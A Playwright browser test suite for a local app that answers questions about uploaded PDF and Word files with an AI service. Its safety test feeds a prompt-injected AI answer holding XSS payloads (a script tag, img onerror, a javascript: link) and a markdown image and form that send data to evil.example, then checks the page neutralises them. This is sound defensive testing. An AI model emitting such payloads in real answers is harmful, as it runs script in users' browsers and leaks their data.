"""The page, used in Chrome the way a person would: by what is written on it."""
import re
import threading

import httpx2
import openai
import pytest
import uvicorn

from fakes import PausedEmbeddings, eventually
from samples import HANDBOOK, docx, pdf
from server import create_app

pytest.importorskip("playwright")
from playwright.sync_api import expect, sync_playwright  # noqa: E402

TIMED_OUT = openai.APITimeoutError(httpx2.Request("POST", "http://ai/v1"))

expect.set_options(timeout=20_000)  # indexes are flushed to disk, which takes long on a busy one


class Site:
    """The real server, on a free port."""

    def __init__(self, app):
        self._server = uvicorn.Server(uvicorn.Config(app, host="127.0.0.1", port=0, lifespan="off", log_level="error"))
        self._thread = threading.Thread(target=self._server.run)
        self._thread.start()
        eventually(lambda: self._server.started)
        self.url = f"http://localhost:{self._server.servers[0].sockets[0].getsockname()[1]}"

    def stop(self):
        self._server.should_exit = self._server.force_exit = True
        self._thread.join()


@pytest.fixture
def site(library, llm, ai_settings):
    site = Site(create_app(library, lambda: llm))
    yield site
    site.stop()


@pytest.fixture(scope="session")
def browser():
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(channel="chrome")
        yield browser
        browser.close()


@pytest.fixture
def page(browser, site):
    context = browser.new_context(permissions=["clipboard-read", "clipboard-write"])
    page = context.new_page()
    problems = []
    page.on("pageerror", lambda error: problems.append(f"script error: {error}"))
    page.on(
        "console",
        lambda message: message.type == "error"
        and not message.text.startswith("Failed to load resource")  # a refusal by the server, which the page explains
        and problems.append(f"console error: {message.text}"),
    )
    page.on("request", lambda r: r.url.startswith((site.url, "blob:")) or problems.append(f"request to {r.url}"))
    page.goto(site.url)
    yield page
    context.close()
    assert problems == []


@pytest.fixture
def pause():
    """Makes pauses for the AI's replies. Each one lasts until the test calls set() on it."""
    pauses = []

    def make():
        pauses.append(threading.Event())
        return pauses[-1]

    yield make
    for event in pauses:
        event.set()


def add(page, *files, button="Add document"):
    with page.expect_file_chooser() as chooser:
        page.get_by_role("button", name=button).click()
    chooser.value.set_files([{"name": name, "mimeType": "", "buffer": data} for name, data in files])


def documents(page):
    return page.get_by_role("list", name="Documents")


def question_box(page):
    return page.get_by_role("textbox", name="Question about")


def wait_until_ready(page):
    expect(page.get_by_role("button", name="Send")).to_be_enabled()


def ask(page, question):
    question_box(page).fill(question)
    question_box(page).press("Enter")


def turn(page, question):
    """One question on the page, together with everything under it."""
    return page.get_by_role("article").filter(has=page.get_by_role("heading", name=question, exact=True))


def open_document(page, name):
    documents(page).get_by_role("button", name=re.compile(f"^{re.escape(name)}")).click()


@pytest.fixture
def handbook(page):
    """The page with handbook.pdf added and open."""
    add(page, ("handbook.pdf", HANDBOOK))
    expect(documents(page)).to_contain_text("3 pages")
    wait_until_ready(page)
    return page


# Adding documents


def test_first_visit_says_what_to_do_and_where_files_go(page):
    expect(page.get_by_role("heading", name="Ask a question.")).to_be_visible()
    expect(page.get_by_text("Files stay on this computer.")).to_be_visible()
    expect(page.get_by_text("sends the matching passages and the chat so far to the AI service")).to_be_visible()
    expect(question_box(page)).to_be_hidden()

    add(page, ("handbook.pdf", HANDBOOK), button="Choose a file")
    expect(page.get_by_role("heading", name="handbook.pdf")).to_be_visible()


def test_added_document_opens_ready_for_a_question(page):
    add(page, ("handbook.pdf", HANDBOOK))

    expect(page.get_by_role("heading", name="handbook.pdf")).to_be_visible()
    expect(documents(page)).to_contain_text("3 pages")
    wait_until_ready(page)
    expect(question_box(page)).to_be_focused()
    expect(page).to_have_title("handbook.pdf · PDF Assistant")
    expect(page.get_by_text("Questions about the content work best")).to_be_visible()


def test_documents_can_be_dropped_on_the_page(page):
    page.evaluate(
        """([name, bytes]) => {
            const files = new DataTransfer();
            files.items.add(new File([new Uint8Array(bytes)], name));
            for (const type of ["dragenter", "dragover"])
                document.body.dispatchEvent(new DragEvent(type, { dataTransfer: files, bubbles: true, cancelable: true }));
            window.drop = () =>
                document.body.dispatchEvent(new DragEvent("drop", { dataTransfer: files, bubbles: true, cancelable: true }));
        }""",
        ["handbook.pdf", list(HANDBOOK)],
    )
    expect(page.get_by_text("Drop to add")).to_be_visible()

    page.evaluate("drop()")

    expect(page.get_by_text("Drop to add")).to_be_hidden()
    expect(documents(page)).to_contain_text("handbook.pdf")


def test_several_at_once_and_refusals(page, tmp_path):
    files = {
        "notes.txt": b"hello",
        "handbook.pdf": HANDBOOK,
        "huge.pdf": b" " * (50 * 1024 * 1024 + 1),
        "picnic.docx": docx("The annual picnic is held at the river."),
    }
    for name, data in files.items():
        (tmp_path / name).write_bytes(data)
    with page.expect_file_chooser() as chooser:
        page.get_by_role("button", name="Add document").click()
    chooser.value.set_files([tmp_path / name for name in files])

    expect(page.get_by_text("notes.txt: Only PDF and DOCX files can be added.")).to_be_visible()
    expect(page.get_by_text("huge.pdf: This file is larger than the 50 MB limit.")).to_be_visible()
    expect(documents(page).get_by_role("listitem")).to_have_count(2)
    expect(documents(page)).to_contain_text("Word document")
    expect(page.get_by_role("heading", name="handbook.pdf")).to_be_visible()  # the first one added opens

    add(page, ("recipes.pdf", HANDBOOK))
    expect(documents(page)).to_contain_text("recipes.pdf")
    expect(page.get_by_text("notes.txt")).to_be_hidden()


def test_unreadable_document_says_why(page):
    add(page, ("scan.pdf", pdf("")))

    message = "No text found. If this is a scan, its pages can't be read yet."
    expect(documents(page)).to_contain_text(message)
    expect(page.get_by_role("main")).to_contain_text(message)
    expect(question_box(page)).to_be_hidden()


class TestWhileIndexing:
    @pytest.fixture
    def embeddings(self):
        return PausedEmbeddings()

    def test_progress_is_shown_and_other_documents_can_be_used(self, page, embeddings, llm):
        embeddings.batches.release()
        add(page, ("handbook.pdf", HANDBOOK))
        wait_until_ready(page)

        add(page, ("long.pdf", pdf(*[f"This is page number {n}." for n in range(70)])))
        expect(page.get_by_role("main")).to_contain_text("You can ask questions as soon as it's done.")
        embeddings.batches.release()
        expect(documents(page)).to_contain_text("Indexing… 45%")

        open_document(page, "handbook.pdf")
        llm.replies = [["Every Tuesday."]]
        ask(page, "When are the roses watered?")
        expect(turn(page, "When are the roses watered?")).to_contain_text("Every Tuesday.")

        embeddings.batches.release(2)
        expect(documents(page)).to_contain_text("70 pages")

    def test_question_can_be_typed_before_the_document_is_ready(self, page, embeddings, llm):
        add(page, ("handbook.pdf", HANDBOOK))
        expect(page.get_by_text("The first document takes longer")).to_be_visible()
        llm.replies = [["Every Tuesday."]]
        question_box(page).fill("When are the roses watered?")
        question_box(page).press("Enter")
        expect(page.get_by_role("button", name="Send")).to_be_disabled()
        expect(question_box(page)).to_have_value("When are the roses watered?")

        embeddings.batches.release()
        wait_until_ready(page)
        question_box(page).press("Enter")
        expect(page.get_by_role("article")).to_contain_text("Every Tuesday.")


# Asking


def test_answer_is_formatted_and_can_be_checked(handbook, llm):
    page = handbook
    llm.replies = [["Once a week:\n\n1. On **Tues", "day**\n2. In the morning"]]

    ask(page, "When are the roses watered?")

    answer = turn(page, "When are the roses watered?")
    expect(answer.locator("strong")).to_have_text("Tuesday")
    expect(answer.locator("ol li")).to_have_count(2)
    expect(question_box(page)).to_have_value("")
    expect(question_box(page)).to_be_focused()

    flags = answer.get_by_role("button", name=re.compile(r"^Page \d"))
    expect(flags).to_have_count(3)
    expect(flags.first).to_have_text("Page 2")  # the best match
    passage = answer.get_by_text("The roses are watered every Tuesday.")
    expect(passage).to_be_hidden()

    flags.first.click()
    expect(passage).to_be_visible()
    link = answer.get_by_role("link", name="Open page 2 in the PDF")
    expect(link).to_have_attribute("href", re.compile(r"^/api/documents/[0-9a-f]{32}/file#page=2$"))
    expect(link).to_have_attribute("target", "_blank")

    flags.first.click()
    expect(passage).to_be_hidden()


def test_passages_from_the_same_page_share_a_button(page, llm):
    long_page = "\n".join(f"Rule {n}: the roses and the gate and the hall are looked after by member {n}." for n in range(40))
    add(page, ("rules.pdf", pdf(long_page)))
    wait_until_ready(page)
    llm.replies = [["By the members."]]

    ask(page, "Who looks after the roses?")

    answer = turn(page, "Who looks after the roses?")
    expect(answer.get_by_role("button", name=re.compile("^Page"))).to_have_count(1)
    answer.get_by_role("button", name="Page 1").click()
    assert answer.locator("blockquote").count() > 1


def test_opened_passage_scrolls_into_view(handbook, llm):
    page = handbook
    page.set_viewport_size({"width": 1280, "height": 400})
    llm.replies = [["Every Tuesday.\n\n" * 12]]
    ask(page, "When are the roses watered?")
    answer = turn(page, "When are the roses watered?")
    expect(answer.get_by_role("button", name="Copy")).to_be_in_viewport()

    answer.get_by_role("button", name="Page 2").click()

    expect(answer.get_by_text("The roses are watered every Tuesday.")).to_be_in_viewport(ratio=1)
    expect(answer.get_by_role("link", name="Open page 2 in the PDF")).to_be_in_viewport(ratio=1)


def test_wide_window_shows_the_best_passage_beside_the_answer(handbook, llm):
    page = handbook
    page.set_viewport_size({"width": 1536, "height": 730})
    llm.replies = [["Every Tuesday."], ["When does the library close?"], ["At nine."]]

    ask(page, "When are the roses watered?")

    first = turn(page, "When are the roses watered?")
    roses = first.get_by_text("The roses are watered every Tuesday.")
    expect(roses).to_be_in_viewport(ratio=1)
    expect(first.get_by_role("button", name="Page 2")).to_have_attribute("aria-expanded", "true")
    answer = first.locator(".sheet").bounding_box()
    assert roses.bounding_box()["x"] >= answer["x"] + answer["width"]

    ask(page, "When does the library close?")  # only the newest answer keeps its passage open
    second = turn(page, "When does the library close?")
    expect(second.locator("blockquote").first).to_be_visible()
    expect(roses).to_be_hidden()

    page.reload()
    expect(second.locator("blockquote").first).to_be_visible()
    expect(roses).to_be_hidden()


def test_word_passages_are_numbered(page, llm):
    add(page, ("picnic.docx", docx("The annual picnic is held at the river.")))
    wait_until_ready(page)
    llm.replies = [["At the river."]]

    ask(page, "Where is the picnic?")

    answer = turn(page, "Where is the picnic?")
    answer.get_by_role("button", name="Passage 1").click()
    expect(answer.get_by_text("The annual picnic is held at the river.")).to_be_visible()
    expect(answer.get_by_role("link")).to_have_count(0)


def test_waiting_is_explained_step_by_step(handbook, llm, pause):
    page = handbook
    searching, writing, halfway = pause(), pause(), pause()
    llm.replies = [["Every Tuesday."], [searching, "When does it close?"], [writing, "At ", halfway, "nine."]]
    ask(page, "When are the roses watered?")
    expect(turn(page, "When are the roses watered?")).to_contain_text("Every Tuesday.")

    ask(page, "And the library?")

    answer = turn(page, "And the library?")
    expect(answer).to_contain_text("Searching the document…")
    searching.set()
    expect(answer).to_contain_text("Writing the answer…")
    writing.set()
    expect(answer.locator(".answer")).to_have_text("At")
    expect(answer).not_to_contain_text("Writing the answer…")
    halfway.set()
    expect(answer.locator(".answer")).to_have_text("At nine.")


def test_follow_up_remembers_the_chat(handbook, llm):
    page = handbook
    llm.replies = [["Every Tuesday."], ["When does the library close?"], ["At nine."]]

    ask(page, "When are the roses watered?")
    expect(turn(page, "When are the roses watered?")).to_contain_text("Every Tuesday.")
    ask(page, "And when does the library close?")
    expect(turn(page, "And when does the library close?")).to_contain_text("At nine.")

    assert llm.requests[-1][1:] == [
        ("human", "When are the roses watered?"),
        ("ai", "Every Tuesday."),
        ("human", "And when does the library close?"),
    ]


def test_shift_enter_adds_a_line_and_enter_sends(handbook, llm):
    page = handbook
    llm.replies = [["Yes."]]

    question_box(page).press_sequentially("First line")
    question_box(page).press("Shift+Enter")
    question_box(page).press_sequentially("second line")
    expect(page.get_by_role("article")).to_have_count(0)
    question_box(page).press("Enter")

    expect(page.get_by_role("article")).to_contain_text("Yes.")
    assert llm.requests[0][-1] == ("human", "First line\nsecond line")


def test_enter_that_confirms_a_word_does_not_send(handbook):
    """Input methods, such as the ones for typing Hindi, use Enter to accept a word."""
    page = handbook
    question_box(page).fill("गुलाब")
    question_box(page).dispatch_event("keydown", {"key": "Enter", "isComposing": True, "bubbles": True, "cancelable": True})

    expect(question_box(page)).to_have_value("गुलाब")
    expect(page.get_by_role("article")).to_have_count(0)


def test_blank_question_is_not_sent(handbook):
    page = handbook
    ask(page, "   ")
    page.get_by_role("button", name="Send").click()

    expect(page.get_by_role("article")).to_have_count(0)


def test_answer_can_be_copied(handbook, llm):
    page = handbook
    llm.replies = [["Every **Tuesday**."]]
    ask(page, "When are the roses watered?")

    turn(page, "When are the roses watered?").get_by_role("button", name="Copy").click()

    expect(page.get_by_role("button", name="Copied")).to_be_visible()
    assert page.evaluate("navigator.clipboard.readText()") == "Every **Tuesday**."


# Stopping and failing


def test_stopping_keeps_what_was_written(handbook, llm, pause):
    page = handbook
    halfway = pause()
    llm.replies = [["Every Tuesday, ", halfway, "and more."], ["What about Tuesday?"], ["It is a weekday."]]
    ask(page, "When are the roses watered?")
    answer = turn(page, "When are the roses watered?")
    expect(answer.locator(".answer")).to_have_text("Every Tuesday,")

    page.get_by_role("button", name="Stop").click()
    halfway.set()
    eventually(lambda: llm.cut_short)  # or the AI goes on writing, and charging, for nobody

    expect(answer).to_contain_text("Stopped")
    expect(answer.locator(".answer")).to_have_text("Every Tuesday,")
    expect(page.get_by_role("button", name="Send")).to_be_visible()

    ask(page, "Why then?")  # the part that was written is still there to refer to
    expect(turn(page, "Why then?")).to_contain_text("It is a weekday.")
    assert ("ai", "Every Tuesday, ") in llm.requests[-1]
    expect(answer.locator(".answer")).to_have_text("Every Tuesday,")


def test_next_question_can_be_typed_while_waiting(handbook, llm, pause):
    page = handbook
    halfway = pause()
    llm.replies = [["Every ", halfway, "Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("button", name="Stop")).to_be_visible()

    question_box(page).press_sequentially("And the library?")
    question_box(page).press("Enter")  # not yet: one answer at a time
    halfway.set()

    expect(turn(page, "When are the roses watered?")).to_contain_text("Every Tuesday.")
    expect(page.get_by_role("article")).to_have_count(1)
    expect(question_box(page)).to_have_value("And the library?")


def test_failed_answer_can_be_tried_again(handbook, llm):
    page = handbook
    llm.replies = [[TIMED_OUT], ["Every Tuesday."], ["When does the library close?"], ["At nine."]]
    ask(page, "When are the roses watered?")
    answer = turn(page, "When are the roses watered?")
    expect(answer).to_contain_text("The AI service took too long to answer.")

    answer.get_by_role("button", name="Try again").click()

    expect(answer).to_contain_text("Every Tuesday.")
    expect(answer).not_to_contain_text("too long")
    expect(page.get_by_role("article")).to_have_count(1)


def test_failed_questions_are_not_remembered(handbook, llm):
    page = handbook
    llm.replies = [[TIMED_OUT], ["At nine."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("main")).to_contain_text("too long")

    ask(page, "When does the library close?")
    expect(turn(page, "When does the library close?")).to_contain_text("At nine.")

    assert [kind for kind, _ in llm.requests[-1]] == ["system", "human"]


def test_server_that_stopped_is_explained(handbook, site):
    page = handbook
    site.stop()

    ask(page, "When are the roses watered?")

    answer = turn(page, "When are the roses watered?")
    expect(answer).to_contain_text("Can't reach the server. Check that python server.py is still running.")
    expect(answer.get_by_role("button", name="Try again")).to_be_visible()


def test_reply_that_ends_early_is_not_taken_for_a_whole_answer(handbook):
    page = handbook
    half = '{"type": "passages", "passages": []}\n{"type": "text", "text": "Every "}\n'
    page.route("**/questions", lambda route: route.fulfill(body=half))

    ask(page, "When are the roses watered?")

    answer = turn(page, "When are the roses watered?")
    expect(answer).to_contain_text("Can't reach the server. Check that python server.py is still running.")
    expect(answer.locator(".answer")).to_have_text("Every")
    expect(answer.get_by_role("button", name="Try again")).to_be_visible()


class TestWithoutSettings:
    @pytest.fixture
    def ai_settings(self, monkeypatch):
        monkeypatch.setenv("YANTRA_API_KEY", "")

    def test_missing_settings_are_announced_before_asking(self, page):
        notice = page.get_by_role("main").get_by_role("alert")
        expect(notice).to_contain_text("The AI isn't set up yet. Add YANTRA_API_KEY and YANTRA_BASE_URL to the .env file")


# Chats


def test_chat_survives_a_reload(handbook, llm):
    page = handbook
    llm.replies = [["Every Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(turn(page, "When are the roses watered?")).to_contain_text("Every Tuesday.")

    page.reload()

    answer = turn(page, "When are the roses watered?")
    expect(answer).to_contain_text("Every Tuesday.")
    expect(answer.get_by_role("button", name="Page 2")).to_be_visible()


def test_reload_during_an_answer_offers_to_try_again(handbook, llm, pause):
    page = handbook
    llm.replies = [["Every ", pause(), "Tuesday."], ["Every Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("main")).to_contain_text("Every")

    page.reload()

    answer = turn(page, "When are the roses watered?")
    expect(answer).to_contain_text("This answer was interrupted.")
    answer.get_by_role("button", name="Try again").click()
    expect(answer).to_contain_text("Every Tuesday.")


def test_each_document_has_its_own_chat(handbook, llm):
    page = handbook
    llm.replies = [["Every Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("article")).to_contain_text("Every Tuesday.")
    question_box(page).fill("half a question")

    add(page, ("recipes.pdf", pdf("Boil the rice for twelve minutes.")))
    expect(page.get_by_role("heading", name="recipes.pdf")).to_be_visible()
    expect(page.get_by_role("article")).to_have_count(0)
    expect(question_box(page)).to_have_value("")

    page.go_back()
    expect(page.get_by_role("heading", name="handbook.pdf")).to_be_visible()
    expect(page.get_by_role("article")).to_contain_text("Every Tuesday.")
    expect(question_box(page)).to_have_value("half a question")


def test_answer_continues_while_another_document_is_open(handbook, llm, pause):
    page = handbook
    halfway = pause()
    llm.replies = [["Every ", halfway, "Tuesday."]]
    add(page, ("recipes.pdf", pdf("Boil the rice for twelve minutes.")))
    expect(page.get_by_role("heading", name="recipes.pdf")).to_be_visible()
    open_document(page, "handbook.pdf")
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("main")).to_contain_text("Every")

    open_document(page, "recipes.pdf")
    expect(page.get_by_role("button", name="Send")).to_be_visible()
    halfway.set()
    page.wait_for_function("JSON.stringify(localStorage).includes('Every Tuesday.')")
    expect(page.get_by_role("article")).to_have_count(0)

    open_document(page, "handbook.pdf")
    expect(turn(page, "When are the roses watered?").locator(".answer")).to_have_text("Every Tuesday.")


def test_clearing_a_chat(handbook, llm):
    page = handbook
    expect(page.get_by_role("button", name="Clear chat")).to_be_hidden()
    llm.replies = [["Every Tuesday."], ["At nine."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("article")).to_contain_text("Every Tuesday.")

    page.get_by_role("button", name="Clear chat").click()
    page.get_by_role("dialog").get_by_role("button", name="Cancel").click()
    expect(page.get_by_role("article")).to_have_count(1)

    page.get_by_role("button", name="Clear chat").click()
    page.get_by_role("dialog").get_by_role("button", name="Clear chat").click()
    expect(page.get_by_role("article")).to_have_count(0)

    ask(page, "When does the library close?")
    expect(page.get_by_role("article")).to_contain_text("At nine.")
    assert [kind for kind, _ in llm.requests[-1]] == ["system", "human"]  # nothing is remembered
    page.reload()
    expect(page.get_by_role("article")).to_have_count(1)


# Removing documents


def test_removing_a_document(handbook, llm, library):
    page = handbook
    llm.replies = [["Every Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("article")).to_contain_text("Every Tuesday.")
    add(page, ("recipes.pdf", pdf("Boil the rice for twelve minutes.")))
    expect(page.get_by_role("heading", name="recipes.pdf")).to_be_visible()
    open_document(page, "handbook.pdf")
    expect(page.get_by_role("article")).to_have_count(1)

    page.get_by_role("button", name="Remove handbook.pdf").click()
    dialog = page.get_by_role("dialog", name="Remove handbook.pdf?")
    expect(dialog).to_contain_text("Your original file isn't touched.")
    page.keyboard.press("Escape")
    expect(dialog).to_be_hidden()
    expect(documents(page).get_by_role("listitem")).to_have_count(2)

    page.get_by_role("button", name="Remove handbook.pdf").click()
    dialog.get_by_role("button", name="Remove").click()

    expect(page.get_by_role("heading", name="recipes.pdf")).to_be_visible()
    expect(documents(page).get_by_role("listitem")).to_have_count(1)
    assert [doc["name"] for doc in library.all()] == ["recipes.pdf"]
    assert "roses" not in page.evaluate("JSON.stringify(localStorage)")

    page.get_by_role("button", name="Remove recipes.pdf").click()
    page.get_by_role("dialog").get_by_role("button", name="Remove").click()
    expect(page.get_by_role("heading", name="Ask a question.")).to_be_visible()


def test_removing_a_document_while_it_is_being_asked(handbook, llm, pause):
    page = handbook
    halfway = pause()
    llm.replies = [["Every ", halfway, "Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("main")).to_contain_text("Every")

    page.get_by_role("button", name="Remove handbook.pdf").click()
    page.get_by_role("dialog").get_by_role("button", name="Remove").click()

    expect(page.get_by_role("heading", name="Ask a question.")).to_be_visible()
    halfway.set()
    page.wait_for_timeout(300)
    assert "roses" not in page.evaluate("JSON.stringify(localStorage)")


def test_chats_of_documents_that_no_longer_exist_are_deleted(handbook, llm, library):
    page = handbook
    llm.replies = [["Every Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("article")).to_contain_text("Every Tuesday.")
    page.evaluate("localStorage.setItem('someone-elses', 'kept')")
    library.remove(library.all()[0]["id"])  # for example from another browser

    page.reload()

    expect(page.get_by_role("heading", name="Ask a question.")).to_be_visible()
    assert page.evaluate("Object.keys(localStorage)") == ["someone-elses"]


# Safety


def test_hostile_answer_is_harmless(handbook, llm):
    """A document can tell the AI what to write. The page fixture also checks that nothing is requested elsewhere."""
    page = handbook
    llm.replies = [
        [
            "<script>window.hacked = 1</script>\n\n"
            "<img src=x onerror='window.hacked = 2'>\n\n"
            "![chart](https://evil.example/?stolen=secret)\n\n"
            "<style>body { display: none }</style>\n\n"
            "<form action='https://evil.example'><input name=key></form>\n\n"
            "[bad link](javascript:window.hacked=3) and [good link](https://example.com/page)\n\n"
            "| A | B |\n|---|---|\n| one<br>two | List<String> |\n\n"
            "The end."
        ]
    ]

    ask(page, "When are the roses watered?")

    answer = turn(page, "When are the roses watered?").locator(".answer")
    expect(answer).to_contain_text("The end.")
    assert page.evaluate("window.hacked") is None
    expect(answer.locator("script, img, style, form, input")).to_have_count(0)
    expect(answer.get_by_role("link")).to_have_count(1)
    expect(answer.get_by_role("link", name="good link")).to_have_attribute("rel", re.compile("noreferrer"))
    expect(answer).to_contain_text("<script>window.hacked = 1</script>")  # shown as text, not dropped
    expect(answer).to_contain_text("List<String>")
    expect(answer.locator("td br")).to_have_count(1)


# Layout


def test_narrow_window_puts_documents_above_the_chat(handbook):
    page = handbook
    page.set_viewport_size({"width": 400, "height": 800})

    assert page.evaluate("document.documentElement.scrollWidth") <= 400
    assert documents(page).bounding_box()["y"] < page.get_by_role("main").bounding_box()["y"]
    expect(question_box(page)).to_be_in_viewport()
    expect(page.get_by_role("button", name="Add document")).to_be_in_viewport()


def test_open_document_stays_in_sight_when_others_are_added(page):
    page.set_viewport_size({"width": 400, "height": 800})
    add(page, ("Minutes of the first meeting.pdf", HANDBOOK))
    expect(documents(page)).to_contain_text("3 pages")

    later = ["Minutes of the second meeting.pdf", "Minutes of the third meeting.pdf", "Minutes of the fourth meeting.pdf"]
    add(page, *[(name, HANDBOOK) for name in later])  # the first of these opens, and the others are listed before it

    expect(documents(page).get_by_role("listitem")).to_have_count(4)
    expect(page.get_by_role("heading", name="Minutes of the second meeting.pdf")).to_be_visible()
    expect(documents(page).locator("[aria-current]")).to_be_in_viewport(ratio=1)


def test_nothing_moves_when_less_motion_is_asked_for(browser, site, llm, pause):
    page = browser.new_page(reduced_motion="reduce")
    moving = lambda: page.evaluate("document.getAnimations().map((animation) => animation.animationName ?? animation.id)")
    page.goto(site.url)
    expect(page.get_by_role("heading", name="Ask a question.")).to_be_visible()
    assert moving() == []

    add(page, ("handbook.pdf", HANDBOOK), ("recipes.pdf", pdf("Boil the rice for twelve minutes.")))
    expect(documents(page)).to_contain_text("1 page")
    open_document(page, "recipes.pdf")
    open_document(page, "handbook.pdf")
    wait_until_ready(page)
    assert moving() == []

    halfway = pause()
    llm.replies = [[halfway, "Every Tuesday."]]
    ask(page, "When are the roses watered?")
    expect(page.get_by_role("main")).to_contain_text("Writing the answer…")
    assert moving() == []

    halfway.set()
    page.get_by_role("button", name="Page 2").click()
    expect(page.get_by_text("The roses are watered every Tuesday.")).to_be_visible()
    assert moving() == []
    page.close()


def test_passages_can_be_read_in_high_contrast_mode(handbook, llm):
    """Windows replaces the colours there, and highlighted text became black on black."""
    page = handbook
    page.emulate_media(forced_colors="active")
    llm.replies = [["Every Tuesday."]]
    ask(page, "When are the roses watered?")
    page.get_by_role("button", name="Page 2").click()

    passage = page.get_by_text("The roses are watered every Tuesday.")
    colours = "(mark) => [getComputedStyle(mark).color, getComputedStyle(mark).backgroundColor]"
    assert passage.evaluate(colours) == ["rgb(0, 0, 0)", "rgb(255, 255, 0)"]


def test_full_storage_is_reported_and_the_chat_goes_on(handbook, llm):
    page = handbook
    page.evaluate("() => { Storage.prototype.setItem = () => { throw new DOMException('full', 'QuotaExceededError') } }")
    llm.replies = [["Every Tuesday."]]

    ask(page, "When are the roses watered?")

    expect(page.get_by_role("article")).to_contain_text("Every Tuesday.")
    expect(page.get_by_role("main").get_by_role("alert")).to_contain_text("This browser's storage is full")
